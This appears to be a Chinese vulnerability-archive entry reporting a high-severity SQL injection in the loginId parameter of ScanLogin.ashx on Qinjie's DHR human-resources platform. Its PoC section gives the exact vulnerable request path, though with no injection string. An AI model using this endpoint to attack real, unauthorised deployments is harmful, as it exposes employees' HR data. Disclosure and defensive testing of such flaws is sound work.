---
title: 深圳勤杰软件有限公司勤杰DHR数智人力资源共享平台ScanLogin.ashx loginId参数存在SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 勤杰DHR数智人力资源共享平台
published: '2025-12-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10525.html
biupoc_url: https://poc.biu.life/ti/nvJyPd3gb9MTWHVi1-kbvJ-_33-dQphx1FHBnf-yVR7b4jSu7izQzh70Ag4n3HPDFhYaUJQgO4TsfVkLVQ6eZWes0zy8z8ZiFClSXQzOoC6z_R9zfNkyyO2brpghNcqFEtWIpDCh2qu0xgWxrU3jdkP10eiFL6i2ajg52aWWORZjV2yrzRIn
references:
- https://www.ddpoc.com/DVB-2025-10525.html
- https://bdziyi.com/60915/
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://www.gm7.org/archives/32778
- https://vip.bdziyi.com/category/ldxq/page/4/
---

# 深圳勤杰软件有限公司勤杰DHR数智人力资源共享平台ScanLogin.ashx loginId参数存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nvJyPd3gb9MTWHVi1-kbvJ-_33-dQphx1FHBnf-yVR7b4jSu7izQzh70Ag4n3HPDFhYaUJQgO4TsfVkLVQ6eZWes0zy8z8ZiFClSXQzOoC6z_R9zfNkyyO2brpghNcqFEtWIpDCh2qu0xgWxrU3jdkP10eiFL6i2ajg52aWWORZjV2yrzRIn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：勤杰DHR数智人力资源共享平台
- **收录日期**：2025-12-23
- **PoC 状态**：Public

## 描述

勤杰DHR数智人力资源共享平台ScanLogin.ashx loginId参数存在SQL注入,攻击者可通过该漏洞获取数据库敏感信息。

## PoC

```http
GET /HandlerNoPri/ScanLogin.ashx?Action=GetCodeStatus&loginId= HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_深圳勤杰软件有限公司勤杰dhr数智人力资源共享平台scanlogin-ashx-loginid参数存在sql注入.http`](../../pocs/2025/2025_深圳勤杰软件有限公司勤杰dhr数智人力资源共享平台scanlogin-ashx-loginid参数存在sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10525.html
- https://bdziyi.com/60915/
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://www.gm7.org/archives/32778
- https://vip.bdziyi.com/category/ldxq/page/4/
